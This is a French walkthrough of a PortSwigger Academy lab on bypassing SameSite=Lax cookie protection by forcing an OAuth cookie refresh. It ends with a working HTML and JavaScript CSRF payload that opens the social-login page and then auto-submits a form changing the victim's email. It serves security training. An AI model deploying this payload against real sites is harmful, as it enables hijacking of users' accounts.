---
icon: repeat
---

# Bypass de SameSite=Lax via rafraîchissement de cookie

### SameSite Lax bypass via cookie refresh

{% embed url="https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-cookie-refresh" %}

La fonction de modification d’e-mail de l’application est vulnérable à une attaque CSRF. L’objectif du lab est de forcer le changement d’adresse e-mail d’un utilisateur victime en hébergeant la démonstration sur l’exploit server fourni.

<figure><img src="../../.gitbook/assets/image (374).png" alt="" width="563"><figcaption></figcaption></figure>

Le laboratoire supporte l’authentification OAuth via un fournisseur externe. On peut se connecter avec l’identifiant fourni (`wiener:peter`). Lors du processus d’authentification, une page de domaine différent est utilisée pour l’identification OAuth.

<figure><img src="../../.gitbook/assets/image (373).png" alt="" width="553"><figcaption></figcaption></figure>

`You have successfully logged in with your social media account`

* Après connexion via le fournisseur social, la réponse contient un cookie d’authentification dont l’attribut `SameSite` est réglé sur `Lax`.

<figure><img src="../../.gitbook/assets/image (375).png" alt=""><figcaption></figcaption></figure>

Si l’on se déconnecte puis que l’on relance le flux d’authentification sans retaper le mot de passe, la session est réétablie : un **nouveau** cookie de session est émis.

* → En pratique, cela signifie que si un utilisateur a cliqué sur « logout », il devra à nouveau cliquer sur « login » pour être redirigé vers le site et récupérer la nouvelle cookie de session.
* Grâce à ce comportement de « rafraîchissement » de cookie pendant l’authentification via le domaine tiers, il est possible d’envisager une séquence où une requête initiale vers la page d’authentification permet de récupérer/établir la cookie de session, puis une seconde action (côté client) déclenche la requête qui modifie l’e-mail dans le compte de l’utilisateur.

```html
<form class="login-form" name="change-email-form"
      action="https://0a6100a60304c671804803f0005200d7.web-security-academy.net/my-account/change-email"
      method="POST">
  <input type="hidden" name="email" value="hacked@byjordan" />
</form>

<script>
  window.open("https://0a6100a60304c671804803f0005200d7.web-security-academy.net/social-login", "_blank");
  setTimeout("document.forms['change-email-form'].submit()", 5000);
</script>
```
